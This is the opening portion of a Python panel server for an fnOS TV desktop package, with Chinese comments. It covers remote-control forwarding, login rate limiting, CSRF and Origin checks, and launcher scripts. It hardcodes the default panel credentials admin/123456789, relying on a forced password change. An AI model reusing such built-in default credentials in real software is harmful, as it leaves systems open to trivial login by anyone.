#!/usr/bin/env python3
# coding: utf-8
"""fnos-desktop 核心：桌面环境安装 / 输入法 / 声音 / 桌面启停控制面板。

设计要点：
- 仅使用 Python 标准库，fnOS 自带 python3 即可运行
- 所有对外入口（HTTP 与生命周期脚本）共用同一套逻辑，脚本只是 CLI 薄封装
- 向导值一律视为不可信输入，在此处硬校验
- 安装任务在后台执行并写状态文件，避免安装向导长时间阻塞
"""

import os, sys
# 公共契约包（端口/路径/接口名/内置应用清单只在这里定义一次）。
# 仓库布局从 ../lib 找，装机布局从 /usr/local/bin 找，两条都不需要 PYTHONPATH。
_REPO_LIB = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "lib")
for _cand in ("/usr/local/bin", "/usr/lib/fntv/python", _REPO_LIB):
    if os.path.isdir(os.path.join(_cand, "fntv_contracts")):
        if _cand not in sys.path:
            sys.path.insert(0, _cand)
        break
else:                                            # 契约包缺失就不启动，不猜默认值
    raise SystemExit("fntv_contracts 缺失：安装不完整（面板无法确定端口与路径）")
from fntv_contracts import api as C_API, apps as C_APPS, paths as C_PATHS, ports as C_PORTS
from fntv_contracts import state as C_STATE

import argparse
import glob
import grp
import hashlib
import hmac
import html as _htmllib
import ipaddress
import json
import os
import secrets
import pwd
import re
import filecmp
import shlex
import shutil
import signal
import socket
import ssl
import stat
import subprocess
import sys
import tempfile
import threading
import time
import zipfile
import urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from socketserver import UnixStreamServer, ThreadingMixIn
from urllib.parse import urlparse, parse_qs


# 视频/音频驱动体检模块（同目录 hw_driver.py）。这里用 try 包住是刻意的：
# 驱动模块缺失或导入失败时，面板必须照常启动——否则用户连「修驱动」的入口
# 都打不开，只能 SSH 上去手敲命令，本末倒置。
try:
    import hw_driver
except Exception as _hw_exc:                      # noqa: BLE001
    hw_driver = None
    HW_IMPORT_ERROR = repr(_hw_exc)
else:
    HW_IMPORT_ERROR = ""

# 语音能力声明（同目录 fnos_tv_voice_registry.py）：应用清单里 voice 字段的
# 校验，以及安装时登记接口 /api/tv-voice 共用同一份 schema。模块缺失时面板
# 照常启动，只是不接受新登记（老清单里的声明照样被启动器读）。
try:
    import fnos_tv_voice_registry as voice_registry
except Exception as _vr_exc:                      # noqa: BLE001
    voice_registry = None
    VOICE_REG_IMPORT_ERROR = repr(_vr_exc)
else:
    VOICE_REG_IMPORT_ERROR = ""

# 插件清单/注册表（同目录 fnos_tv_plugin.py）：面板「插件」页直接读写
# plugins.json，安装/卸载走 /usr/local/bin/fnos-tv-plugin。模块缺失时面板
# 照常启动，插件页显示不可用——绝不因为一个可选能力挡住整块面板。
try:
    import fnos_tv_plugin as tv_plugin
except Exception as _tp_exc:                      # noqa: BLE001
    tv_plugin = None
    PLUGIN_IMPORT_ERROR = repr(_tp_exc)
else:
    PLUGIN_IMPORT_ERROR = ""

# 首页 5×4 网格的落位算法（同目录 tv_home_grid.py）：和启动器共用一份，
# 面板拖动的预览位置才和电视上画的一致。它不依赖 PyQt。
try:
    import tv_home_grid as home_grid
except Exception as _hg_exc:                      # noqa: BLE001
    home_grid = None
    HOME_GRID_IMPORT_ERROR = repr(_hg_exc)
else:
    HOME_GRID_IMPORT_ERROR = ""

# AI 助手（同目录 ai_bridge.py）：走用户自己填的 OpenAI 兼容接口，不再依赖
# 本机的豆包 CLI。模块缺失时面板照常启动，只是「AI 助手」卡片显示不可用。
# 和 hw_driver 一样用 try 包住。
try:
    import ai_bridge
except Exception as _ai_exc:                      # noqa: BLE001
    ai_bridge = None
    AI_IMPORT_ERROR = repr(_ai_exc)
else:
    AI_IMPORT_ERROR = ""

# 本机回环接口的共享口令（同目录 local_auth.py）：插件和面板同机同用户，
# 只按来源 IP 放行等于让插件白用 AI Key、借面板起应用。缺失时退回旧行为。
try:
    import local_auth
except Exception as _la_exc:                      # noqa: BLE001
    local_auth = None
    LOCAL_AUTH_IMPORT_ERROR = repr(_la_exc)
else:
    LOCAL_AUTH_IMPORT_ERROR = ""

# 回答语音（同目录 tts_engine.py）：播音腔 / 克隆声线 / 机械音的选型与状态。
# 面板只读写音色配置，真正的合成都走启动器那边（有 PulseAudio 的那个进程）。
try:
    import tts_engine
except Exception as _tts_exc:                     # noqa: BLE001
    tts_engine = None
    TTS_IMPORT_ERROR = repr(_tts_exc)
else:
    TTS_IMPORT_ERROR = ""

# 显示模式（同目录 tv_display.py）：解析 xrandr、挑档位、读写 display.json。
# 启动器用的是同一份模块，两边规则不会走偏。模块缺失时面板照常启动，
# 「显示」卡片显示不可用。
try:
    import tv_display
except Exception as _dp_exc:                      # noqa: BLE001
    tv_display = None
    DISPLAY_IMPORT_ERROR = repr(_dp_exc)
else:
    DISPLAY_IMPORT_ERROR = ""

# 安全路径层（同目录 safe_paths.py）：root 替桌面用户准备家目录时，路径一律
# 逐级 O_NOFOLLOW 打开（审计 2026-12-09 F-01/F-03/F-07，符号链接能把 /etc
# 的属主改给桌面用户）。这个模块**故意不用 try 包住**：它缺失时宁可让面板
# 起不来，也不能悄悄退回「跟随链接 chown」的老路径。
#
# 按文件路径加载而不是 import：单测里有按路径 exec panel.py 的写法（那个
# 目录和 test/tv/unit 里的同名模块会打架），插 sys.path 会污染别的用例。
def _load_safe_paths():
    import importlib.util as _ilu
    _p = os.path.join(os.path.dirname(os.path.abspath(__file__)), "safe_paths.py")
    _spec = _ilu.spec_from_file_location("fnos_safe_paths", _p)
    _mod = _ilu.module_from_spec(_spec)
    _spec.loader.exec_module(_mod)
    return _mod


safe_paths = _load_safe_paths()

APP = "fnos-desktop"

# ---------------------------------------------------------------------------
# 手机遥控转发（M0.2）
#
# FN Connect 只反代「应用子域」——也就是这个面板自己的 18620。所以手机在任何
# 外网要遥控 TV，命令必须从这个面板进；tv_remote_agent 的 18690 只是局域网
# 调试通道，不对外。
#
# 面板在这里做一层薄转发：把 /api/remote/cmd 的 JSON 原样交给代理，把代理的
# JSON 原样回给手机。代理不可达就明确回 agent_unreachable，让手机端去提示，
# 而不是抛 500。
REMOTE_AGENT_URL = os.environ.get("FNOS_TV_REMOTE_AGENT_URL") or (
    "http://127.0.0.1:%d/cmd" % C_PORTS.REMOTE)
# 语音走同一条线，只是端点不同：手机把 WAV 交给这里，这里原样丢给代理识别。
REMOTE_VOICE_URL = os.environ.get(
    "FNOS_TV_REMOTE_VOICE_URL",
    REMOTE_AGENT_URL[:-4] + "/voice" if REMOTE_AGENT_URL.endswith("/cmd") else
    "http://127.0.0.1:%d/voice" % C_PORTS.REMOTE)
# WAV 最大 4MB（代理侧同样限制）。JSON 的 64KB 上限对音频不够用。
MAX_VOICE_BODY = 4 * 1024 * 1024
def _path_prefix():
    """飞牛统一网关下的挂载前缀，例如 /app/fnos-desktop；局域网直连为空。"""
    return os.environ.get("FNOS_TV_PATH_PREFIX", "").rstrip("/")


# 前缀劫持脚本。以前只补 fetch/XHR/EventSource，漏了两条路，而这正是
# 「设了面板密码就进不去」的真凶（2026-12-10 真机复现）：
#   1) <form action="/login"> 是浏览器自己发的整页 POST，不走 fetch。
#      页面虽然挂在 /app/fnos-desktop/ 下，POST 却打到站根 /login ——
#      统一网关（nginx）对站根的 POST 直接回 405 Not Allowed，于是密码
#      一设就只剩一张 405 白页。设密码之前根本没有这次 POST（空密码直接
#      放行），所以这个坑一直没暴露。
#   2) 401 分支里的 location.href=(window._ftvP||function(u){return u})('/login') 同理，是站根 URL，跳出前缀。
#      这类赋值拦不住（location.href 不能改写），所以改成调本脚本暴露的
#      _ftvP() 补前缀，见下面 JS。
# 现在：form 的 action、a 的 href 在 DOMContentLoaded 时统一补前缀，
# _ftvP() 给内联脚本用。P 为空（局域网直连 18620）时全是空操作。
_PFX_JS = (
    "<script>(function(){var P=\"%s\";"
    "function fix(u){if(typeof u!=='string')return u;"
    "if(u.charAt(0)!=='/'||u===P||u.indexOf(P+'/')===0)return u;return P+u;}"
    "window._ftvP=fix;"
    "var f=window.fetch;if(f){window.fetch=function(a,b){try{"
    "if(typeof a==='string')a=fix(a);}catch(e){}return f.call(this,a,b);};}"
    "var o=XMLHttpRequest.prototype.open;"
    "XMLHttpRequest.prototype.open=function(m,u){try{u=fix(u);}catch(e){}"
    "return o.call(this,m,u);};"
    "var es=window.EventSource;if(es){window.EventSource=function(u,c){return new es(fix(u),c);};"
    "window.EventSource.prototype=es.prototype;}"
    "if(P){document.addEventListener('DOMContentLoaded',function(){"
    "var i,fs=document.querySelectorAll('form[action]'),as=document.querySelectorAll('a[href]');"
    "for(i=0;i<fs.length;i++){try{fs[i].setAttribute('action',fix(fs[i].getAttribute('action')));}catch(e){}}"
    "for(i=0;i<as.length;i++){try{as[i].setAttribute('href',fix(as[i].getAttribute('href')));}catch(e){}}"
    "});}"
    "})();</script>"
)


def _inject_prefix(html, pfx):
    """把前缀劫持脚本插到页面最前面（<head> 之后）。"""
    tag = _PFX_JS % pfx
    i = html.find("<head>")
    if i >= 0:
        return html[:i + 6] + tag + html[i + 6:]
    i = html.find("<html")
    if i >= 0:
        j = html.find(">", i)
        if j >= 0:
            return html[:j + 1] + tag + html[j + 1:]
    return tag + html


REMOTE_TOKEN_PATHS = (
    os.environ.get("FNOS_TV_REMOTE_TOKEN_FILE", ""),
    "/usr/local/share/fnos-tv/remote_token",
    "/tmp/tv-remote-token",
)

# 遥控配对窗口（审计 2026-12-09 F-05）。
#
# 发现协议原来是谁问谁拿长期 token：同网段任何人发一个 UDP 包就能当遥控器。
# 现在代理只在「配对窗口」开着的时候才发 token，窗口由这里（root 面板）
# 写一个到期时间戳文件；电视启动后第一次配对（还没成功过）自动开 10 分钟，
# 之后要用户在面板点一下「允许新手机配对」。
REMOTE_PAIR_FILE = os.environ.get(
    "FNOS_TV_REMOTE_PAIR_FILE", "/usr/local/share/fnos-tv/remote-pair")


def remote_pair_until():
    try:
        with open(REMOTE_PAIR_FILE, encoding="utf-8") as fh:
            return float(fh.read().strip() or 0)
    except (OSError, ValueError):
        return 0.0


def remote_pair_left():
    return max(0, int(remote_pair_until() - time.time()))


def remote_pair_open(seconds=120):
    """打开配对窗口（秒）。返回剩余秒数。"""
    try:
        seconds = max(30, min(3600, int(seconds)))
    except (TypeError, ValueError):
        seconds = 120
    until = time.time() + seconds
    safe_paths.write_file(REMOTE_PAIR_FILE, "%.0f\n" % until, mode=0o644,
                          log=log)
    log("手机遥控配对窗口已打开：%d 秒" % seconds)
    return seconds


def _remote_token_paths():
    """token 文件候选，按优先级。桌面用户自己 state 目录里的那份是默认位置。"""
    out = [p for p in REMOTE_TOKEN_PATHS if p]
    try:
        conf = read_conf()
        user = conf.get("user") or detect_user()
        home = user_home(user) if user else ""
        if home:
            out.insert(0, os.path.join(home, ".local", "state", "fnos-tv",
                                       "remote-token"))
    except Exception:                 # noqa: BLE001
        pass
    return out


def _remote_token():
    for path in _remote_token_paths():
        try:
            with open(path, "r", encoding="utf-8") as f:
                tok = f.read().strip()
        except OSError:
            continue
        if tok:
            return tok
    return ""


def remote_agent_cmd(payload, timeout=4):
    """把一条遥控命令转给 TV 端代理，返回代理的 JSON 字典。"""
    import urllib.error
    import urllib.request

    body = json.dumps(payload, ensure_ascii=False).encode()
    req = urllib.request.Request(REMOTE_AGENT_URL, data=body, method="POST")
    req.add_header("Content-Type", "application/json")
    tok = _remote_token()
    if tok:
        req.add_header("X-Tv-Token", tok)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            raw = resp.read().decode("utf-8") or "{}"
        data = json.loads(raw)
        if not isinstance(data, dict):
            return {"ok": False, "error": "agent_bad_reply"}
        return data
    except urllib.error.HTTPError as exc:
        return {"ok": False, "error": "agent_http_%d" % exc.code}
    except Exception as exc:                       # noqa: BLE001
        return {"ok": False, "error": "agent_unreachable", "detail": str(exc)}

def remote_agent_voice(wav, timeout=45):
    """把一段 WAV 原样转给 TV 端代理识别，返回代理的 JSON 字典。

    超时给到 45 秒：代理那边要跑 VAD + vosk，中文短句实测 1~3 秒，
    但电视 CPU 忙的时候会更久，宁可等也别让用户看到「失败」。
    """
    import urllib.error
    import urllib.request

    req = urllib.request.Request(REMOTE_VOICE_URL, data=wav, method="POST")
    req.add_header("Content-Type", "audio/wav")
    tok = _remote_token()
    if tok:
        req.add_header("X-Tv-Token", tok)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            raw = resp.read().decode("utf-8") or "{}"
        data = json.loads(raw)
        if not isinstance(data, dict):
            return {"ok": False, "error": "agent_bad_reply"}
        return data
    except urllib.error.HTTPError as exc:
        # 代理用 400/504 表达「不是 WAV」「识别超时」，把它的 body 带回去，
        # 手机端才能显示 no_speech 这类具体原因而不是一个干巴巴的 504
        try:
            body = exc.read().decode("utf-8") or ""
            data = json.loads(body)
            if isinstance(data, dict):
                data.setdefault("error", "agent_http_%d" % exc.code)
                return data
        except Exception:                          # noqa: BLE001
            pass
        return {"ok": False, "error": "agent_http_%d" % exc.code}
    except Exception as exc:                       # noqa: BLE001
        return {"ok": False, "error": "agent_unreachable", "detail": str(exc)}


# 审计 #8：面板会话 token 表 {密码: (token, 签发时间)}。仅存于面板进程内存；
# 密码更改后旧 token 自动失效，重启面板需重新登录。
# 审计 2026-11-24：token 增加绝对有效期，避免 Cookie 被读走后永久可用。
TOKENS = {}
TOKEN_TTL = 7 * 86400          # 7 天；与 Cookie Max-Age 保持一致

# 登录失败限速：同一来源 IP 在窗口内失败过多就短暂拒绝，挡住局域网暴力猜密码。
_LOGIN_FAILS = {}
_LOGIN_WINDOW = 60             # 秒
_LOGIN_MAX_FAILS = 5
# 默认面板凭据（2026-12-11 用户拍板，替代原「留空 = 局域网免密」语义）：
#   安装完就有密码，账号 admin / 口令 123456789；首次登录强制改密，
#   密码仍是默认值之前，除了改密接口以外一律不开门（不可绕过）。
#   一旦设了非默认密码，访问不再限来源（内网 / 公网 / 反代都能登）。
DEFAULT_PANEL_USER = "admin"
DEFAULT_PANEL_PWD = "123456789"
PWD_MIN_LEN = 8

_LOGIN_MAX_KEYS = 4096         # 字典键上限（见 _login_prune）
_LOGIN_LOCK = threading.Lock()


def _login_key(ip):
    """限速键（BUG-6 修复）：IPv4 按整地址；IPv6 按 /64 前缀聚合。

    局域网 IPv6 主机通常持有整个 /64，按完整地址计数时攻击者换一个源地址
    就重置计数，5 次/60s 的限制形同虚设。

    unix socket 上来的是 "unix:<uid>:<pid>"（见 _UnixHTTPServer.get_request），
    原样当键——不能再统一成一个键，否则谁都能锁死别人。"""
    try:
        import ipaddress
        addr = ipaddress.ip_address(str(ip))
        if addr.version == 6:
            net = ipaddress.ip_network("%s/64" % addr, strict=False)
            return "%s/64" % net.network_address
    except ValueError:
        pass
    return str(ip)


def _login_prune(now, reserve=0):
    """回收登录失败表（审计 FNTV-11 2026-12-10）。

    以前窗口过期只是把 fails 剪成空列表，键一直留着：每个失败过一次的源
    IP 都永久占一个键，字典无界增长。现在窗口外的空键直接摘掉；键数超过
    上限时按「最近一次失败时间」从旧到新淘汰，保证内存有硬顶。

    reserve=1 用于"马上还要插入一个新键"的调用方（_login_note），
    否则淘汰到 MAX 再 append 就成了 MAX+1。
    调用方必须已持有 _LOGIN_LOCK。
    """
    for key in list(_LOGIN_FAILS):
        fails = [t for t in _LOGIN_FAILS[key] if now - t < _LOGIN_WINDOW]
        if fails:
            _LOGIN_FAILS[key] = fails
        else:
            _LOGIN_FAILS.pop(key, None)
    extra = len(_LOGIN_FAILS) - (_LOGIN_MAX_KEYS - reserve)
    if extra > 0:
        oldest = sorted(_LOGIN_FAILS.items(),
                        key=lambda kv: max(kv[1] or [0.0]))[:extra]
        for key, _ in oldest:
            _LOGIN_FAILS.pop(key, None)


def _login_locked(ip):
    """返回 True 表示该 IP（IPv6 按 /64）已被临时锁定。"""
    ip = _login_key(ip)
    now = time.time()
    with _LOGIN_LOCK:
        _login_prune(now)
        fails = _LOGIN_FAILS.get(ip, [])
        if not fails:
            # 空列表不写回：否则每查一次就重建一个永不删除的键。
            _LOGIN_FAILS.pop(ip, None)
            return False
        return len(fails) >= _LOGIN_MAX_FAILS


def _login_note(ip, ok):
    ip = _login_key(ip)
    now = time.time()
    with _LOGIN_LOCK:
        if ok:
            _LOGIN_FAILS.pop(ip, None)
            return
        _login_prune(now, reserve=0 if ip in _LOGIN_FAILS else 1)
        fails = _LOGIN_FAILS.get(ip, [])
        fails.append(now)
        _LOGIN_FAILS[ip] = fails


def _const_eq(a, b):
    """恒定时间字符串比较，且对非 ASCII 安全。

    hmac.compare_digest 只接受纯 ASCII：面板密码允许中文，直接比较会在
    登录时抛 TypeError 导致 500/连接中断（用户表现为「密码再对也登不进」）。
    统一编码为 UTF-8 字节再比较。
    """
    try:
        return hmac.compare_digest(str(a).encode("utf-8"), str(b).encode("utf-8"))
    except Exception:
        return False


_DESKTOP_PORTS = {"5666": "http", "5667": "https"}


def _frame_ancestors(host_header):
    """CSP frame-ancestors 白名单：'self' + 同机飞牛桌面端口（fail-closed）。"""
    extra = (os.environ.get("FNTV_FRAME_ANCESTORS") or "").split()
    host = _host_port(host_header)[0]
    parts = ["'self'"] + list(extra)
    if host and host.replace(".", "").replace("-", "").isalnum():
        allowed = dict(_DESKTOP_PORTS)
        allowed[str(C_PORTS.PANEL)] = "http"
        for port, scheme in sorted(allowed.items()):
            parts.append("%s://%s:%s" % (scheme, host, port))
    return " ".join(parts)


def _host_port(value, scheme="http"):
    """把 `host:port` 或带协议的 Origin 归一成 (hostname, port)。"""
    raw = str(value or "").strip()
    if not raw:
        return ("", None)
    if "://" in raw:
        parsed = urlparse(raw)
        scheme = parsed.scheme or scheme
    else:
        parsed = urlparse("//" + raw)
    try:
        hostname = (parsed.hostname or "").lower()
        port = parsed.port
    except ValueError:
        return ("", None)
    if port is None and scheme in ("http", "https"):
        port = 80 if scheme == "http" else 443
    return (hostname, port)


def _host_port_explicit(value):
    """把 `host:port` / Origin 解成 (hostname, 显式端口)；端口没写就是 None。

    和 _host_port 的区别：这里不替 http/https 补 80/443。浏览器发的 Origin
    一定带端口（https://nas:5667），而反向代理常把 Host 改写成 `$host`——
    nginx 的 $host 只有主机名、端口被摘掉。补默认端口会让两边永远不等。
    """
    raw = str(value or "").strip()
    if not raw:
        return ("", None)
    parsed = urlparse(raw if "://" in raw else "//" + raw)
    try:
        return ((parsed.hostname or "").lower(), parsed.port)
    except ValueError:
        return ("", None)


def _same_site(origin, host, scheme="http"):
    if not origin or not host:
        return False
    if "://" in origin:
        try:
            scheme = urlparse(origin).scheme or scheme
        except ValueError:
            # 畸形 Origin（如 "http://[::1" 括号不配对）解析不了：当成不同源，
            # 不能让它抛到请求处理里变成 500——那条路径只该给出「拒」。
            return False
    oh, op = _host_port_explicit(origin)
    hh, hp = _host_port_explicit(host)
    if not oh or oh != hh:
        return False
    # 主机名一致就够：有一边没写端口（典型是反代摘掉了端口）时，
    # 没法比端口，硬比会把同源登录判成跨站。跨站页面拿不到同一个主机名。
    if op is None or hp is None:
        return True
    return op == hp


def _cross_site(origin, host, forwarded_host="", remote_addr="", sec_fetch_site="",
               allow_opaque_origin=False):
    """带 Origin 的请求是否不可信（跨站 POST 的第一道闸）。

    判定规则：**只要带了 Origin，就必须验得过；验不过就拒。**
      - Origin 缺失 → 不是浏览器发起的跨站请求（curl / 脚本），这里不拦，
        由 Content-Type 那道闸兜（跨站浏览器请求必带 Origin，跑不掉）；
      - Origin 为 "null"（沙箱 iframe、data: 页面）→ 没有可比对的 host，默认拒；
        唯一例外是登录表单（allow_opaque_origin=True）：飞牛桌面客户端的
        app 窗口把面板页面装在不透明源的壳里，表单 POST 一律带 Origin: null，
        真机日志实测 Origin='null' Host='192.0.2.4'。而登录 CSRF 本身没有
        可利用价值（要拿到 cookie 得先知道密码），后续每个 /api/* 仍然要过
        Origin 与 Content-Type 两道闸；
      - Origin 的 host:port 与 Host 不一致 → 默认拒；
      - 反向代理场景：上游代理常把 Host 改写成 127.0.0.1:18620，但浏览器
        Origin 仍是外部域名。只有「连接到本机回环地址」且代理明确给出
        X-Forwarded-Host == Origin 时才放行，避免把 Host 校验放松给公网。
      - Origin 有 host 但服务端收不到 Host → 无从比对，拒。
    """
    origin = (origin or "").strip()
    if not origin:
        return False
    if origin.lower() == "null" and allow_opaque_origin:
        # 只给登录表单开口子，别的路径照旧按跨站拒（见上面第 3 条）。
        return False
    if not host:
        return True
    # 浏览器自己标的 same-origin 最可信：反代把上游 Host 改写成本机回环时，
    # 页面和 /api 请求在浏览器眼里仍是同一个源，Sec-Fetch-Site 会是
    # same-origin。它由浏览器生成，跨站 JS 改不了，比猜 X-Forwarded-Host 稳。
    fetch_site = (sec_fetch_site or "").strip().lower()
    if fetch_site == "same-origin":
        return False
    if _same_site(origin, host):
        return False

    forwarded = (forwarded_host or "").split(",", 1)[0].strip()
    if forwarded and _same_site(origin, forwarded):
        # 只信「请求本身来自回环」或「Host 已被改写成回环」的代理转发。
        local_host = _host_port(host)[0] in ("127.0.0.1", "localhost", "::1")
        local_peer = (remote_addr or "").strip() in ("127.0.0.1", "::1", "")
        if local_host or local_peer:
            return False
    return True


def _detect_version():
    """版本号以已安装的 manifest 为唯一来源，避免代码常量与包版本脱节。

    fnOS 的目录布局有两种：开发态用 /var/apps/<app>/{etc,target,var}，
    运行态 TRIM_PKGETC/TRIM_APPDEST 指向 /usr/local/apps/@appconf|@appcenter/<app>，
    而 manifest 只落在 /var/apps/<app>/manifest。因此这里把两套路径都试一遍，
    任一命中即可。读不到返回 "unknown"，面板会显示 unknown 而不是谎报旧版本。
    """
    candidates = []
    # 1) 运行态：从 PKGETC/APPDEST 向上回溯到 /var/apps/<app> 或 @app* 的上一级
    for base in (PKGETC, APPDEST):
        if not base:
            continue
        d = os.path.dirname(base)
        candidates.append(os.path.join(d, "manifest"))
        candidates.append(os.path.join(d, "..", "manifest"))
    # 2) fnOS 标准安装根目录
    candidates.append("/var/apps/%s/manifest" % APP)
    # 3) 开发目录（直接 python3 跑源码时）
    candidates.append(os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                   "..", "..", "manifest"))
    seen = set()
    for path in candidates:
        path = os.path.normpath(path)
        if path in seen:
            continue
        seen.add(path)
        try:
            with open(path, encoding="utf-8") as fh:
                for line in fh:
                    line = line.strip()
                    if line.startswith("version"):
                        parts = line.split("=", 1)
                        if len(parts) == 2:
                            val = parts[1].strip().strip('"').strip("'")
                            if val:
                                return val
        except OSError:
            continue
    return "unknown"

def _env_dir(var, default):
    """读 TRIM_* 目录环境变量，但必须确实属于本应用。

    真机教训：从别的进程（比如另一个 FPK 的 shell）里手动起面板时，环境里会
    带着 TRIM_PKGETC=/vol1/@appconf/<别的应用>，面板就会把 tv_apps.json 写到
    别人的配置目录里——界面上看着有应用，电视上却读不到。这里做一次归属校验。
    """
    val = (os.environ.get(var) or "").strip()
    if val and os.path.basename(val.rstrip("/")) == APP:
        return val
    return default


PKGETC = _env_dir("TRIM_PKGETC", "/var/apps/%s/etc" % APP)
PKGVAR = _env_dir("TRIM_PKGVAR", "/var/apps/%s/var" % APP)
APPDEST = _env_dir("TRIM_APPDEST", "/var/apps/%s/target" % APP)

CONF_PATH = os.path.join(PKGETC, "desktop.conf")
# AI 助手配置（接口地址/密钥/模型）单独一个文件：desktop.conf 是应用中心
# 写的那份，混在里面会被安装回调整份覆盖。
if ai_bridge is not None:
    try:
        ai_bridge.set_conf_dir(PKGETC)
    except Exception:                             # noqa: BLE001
        # 模块级：此时 log() 还没定义，失败就退回默认目录，不在这里出声
        pass
INITIAL_PWD_PATH = os.path.join(PKGVAR, "panel-initial-password")
STATE_PATH = os.path.join(PKGVAR, "install.state")
LOG_PATH = os.path.join(PKGVAR, "install.log")
LOCK_PATH = os.path.join(PKGVAR, "install.lock")

# ---------------------------------------------------------------- 特权分离
# 面板以包用户 fnos-desktop 运行，一切需要 root 的动作都经这个固定路径的
# helper（sudoers 逐条白名单），详见 docs/privileged-separation.md。
HELPER = "/usr/lib/fntv/privileged/fntv"
# 特权服务客户端模块句柄（见 _privd_client）。None=还没加载；"_ERR" 表示加载失败。
_PRIVD_MOD = None
_PRIVD_MOD_ERR = ""
SPOOL_DIR = "/run/fntv"                    # 归 fnos-desktop 所有，root 只读不写
MEDIATV_SPOOL = os.path.join(SPOOL_DIR, "mediatv.json")
DB_PASS_FILE = "/var/lib/fnos-tv/db.pass"  # 数据库专用角色口令（0600）
DB_ROLE = "fntv_gw"
BUNDLE_USER = "fnos-desktop"          # 应用中心为本包建的用户（uid 每机不同）

APT_ISSUE_PATH = os.path.join(PKGVAR, "apt_issue.txt")
RAW_LOG_PATH = os.path.join(PKGVAR, "install.stdout")

XDG_PROFILE = "/etc/profile.d/fnos-desktop-xdg.sh"
LIGHTDM_DROPIN = "/etc/lightdm/lightdm.conf.d/90-fnos-desktop.conf"
LIGHTDM_OVERRIDE = "/etc/systemd/system/lightdm.service.d/10-fnos-desktop.conf"
AUDIO_HELPER = "/usr/local/bin/fnos-desktop-audio-fix.sh"

# fnos TV 电视桌面：启动器与应用清单。
# 启动器是本应用自带的文件（app/server/fnos-tv-launcher.py），安装时拷到
# /usr/local/bin——会话运行期不依赖应用目录，应用升级/卸载都不会弄断已登录的会话。
# 会话入口 fnos-tv.desktop 由 ensure_tv_session() 现场写入 /usr/share/xsessions。
TV_LAUNCHER = "/usr/local/bin/fnos-tv-launcher"
# TV 素材（背景图 + 各入口图标）部署目录；启动器从这里读 bg.jpg / media.png 等
TV_ASSETS_DIR = "/usr/local/share/fnos-tv/assets"
# tv_apps.json 的只读镜像：@appconf 目录在某些机器上带 ACL，桌面用户读不到，
# 启动器优先读 /var/apps 下的原件，读不到时退回这份镜像。
TV_CONF_MIRROR = C_STATE.TV_APPS.mirrors[0]
# 直播源（聚合 M3U 地址）：面板里填，电视上「直播」应用直接读。
# 存两份：@appconf 下给面板自己读；/usr/local/share 下是 0644 镜像，
# 给桌面用户的直播后端读（@appconf 目录在某些机器上带 ACL，普通用户读不到）。
LIVE_NATIVE_RUN = '/usr/local/bin/fnos-tv-live-native'
LIVE_NATIVE_RUN_BODY = """#!/bin/sh
exec python3 /usr/local/bin/fnos-tv-live-native.py "$@"
"""

# 影视TV（原生点播客户端，PyQt6 + mpv）：随本包分发，源码在 app/native/media-tv/。
# 和直播 / 相册同样的处理：包目录 /var/apps 对桌面用户不可读，安装/升级时
# 整份拷到 /usr/local/bin/fnos-tv-media，入口壳另外生成一个（启动器直接起它）。
# 之前它是独立仓库 + 独立 deploy.sh 用 root 落盘，这次并进来，装一次就有。
MEDIA_TV_DIR = "/usr/local/bin/fnos-tv-media"
MEDIA_TV_RUN = "/usr/local/bin/fnos-tv-media-run"
MEDIA_TV_LOG = "/tmp/fnos-tv-media.log"
# 入口壳的职责见文件内注释；和独立部署时那份平台模板等价，只是把路径写死成
# 包内位置，不需要部署脚本再渲染占位符。
MEDIA_TV_RUN_BODY = """#!/bin/sh
# fnos TV 原生应用入口壳（由 fnos-desktop 生成，勿手改）
#
# 为什么需要这层壳：
#  1. 启动器用 QProcess 起子进程但不读通道 → 子进程输出会被丢弃，也不进
#     ~/.xsession-errors。这里自己重定向到日志，崩溃时才有线索可查。
#  2. 启动器不保证 cwd 与环境；这里显式 cd 并兜底 DISPLAY/XAUTHORITY
#     （手工 ssh 调试时这两个变量不存在）。
#  3. exec 让 python 直接接管：少一层 shell，退出码原样回传给启动器
#     （启动器靠它判断「正常退出」还是「异常退出」）。
APP_DIR="/usr/local/bin/fnos-tv-media"
ENTRY="$APP_DIR/main.py"
LOG="/tmp/fnos-tv-media.log"

: "${DISPLAY:=:0}"
: "${XAUTHORITY:=$HOME/.Xauthority}"
export DISPLAY XAUTHORITY
export PATH="/usr/local/bin:/usr/bin:/bin"
export PYTHONUNBUFFERED=1

mkdir -p "$(dirname "$LOG")" 2>/dev/null || true
# FNTV-12：这个日志以前只 append 不轮转，崩溃重启时会一路涨。
# 超过 4MB 就滚一份（保留上一份），启动时不至于把根分区吃掉。
if [ -f "$LOG" ] && [ "$(stat -c %s "$LOG" 2>/dev/null || echo 0)" -gt 4194304 ]; then
    mv -f "$LOG" "$LOG.1" 2>/dev/null || true
fi
{
    echo "=== $(date '+%F %T') 启动 entry=$ENTRY"
    echo "    uid=$(id -u) user=$(id -un) cwd=$(pwd) args=$*"
    echo "    DISPLAY=$DISPLAY XAUTHORITY=$XAUTHORITY XDG_RUNTIME_DIR=${XDG_RUNTIME_DIR:-}"
} >> "$LOG" 2>&1 || true

cd "$APP_DIR" 2>/dev/null || true
exec python3 "$ENTRY" "$@" >> "$LOG" 2>&1
"""

LIVE_SOURCE_CONF = C_STATE.LIVE_SOURCE.canonical
LIVE_SOURCE_MIRROR = C_STATE.LIVE_SOURCE.mirrors[0]
MAX_M3U_BYTES = 8 * 1024 * 1024   # 8 MB；正常聚合源远小于这个量级
M3U_FETCH_DEADLINE = 30           # 秒；拉取总时限（BUG-5），防慢速响应无限占线程


def read_live_source():
    for path in (LIVE_SOURCE_CONF, LIVE_SOURCE_MIRROR):
        try:
            with open(path, encoding="utf-8") as fh:
                data = json.load(fh)
            if isinstance(data, dict):
                return data
        except (OSError, ValueError):
            continue
    return {}


def write_live_source(m3u, channels=0):
    data = {"m3u": m3u or "", "channels": int(channels or 0),
            "updated": time.strftime("%Y-%m-%d %H:%M:%S")}
    body = json.dumps(data, ensure_ascii=False, indent=2)
    for path, mode in ((LIVE_SOURCE_CONF, 0o600), (LIVE_SOURCE_MIRROR, 0o644)):
        try:
            os.makedirs(os.path.dirname(path), exist_ok=True)
            atomic_write(path, body, mode=mode)
        except OSError as exc:
            log("写直播源配置失败 %s：%r" % (path, exc))
    return data


def sync_live_source_mirror():
    """把 root 私有配置同步成桌面可读的镜像。

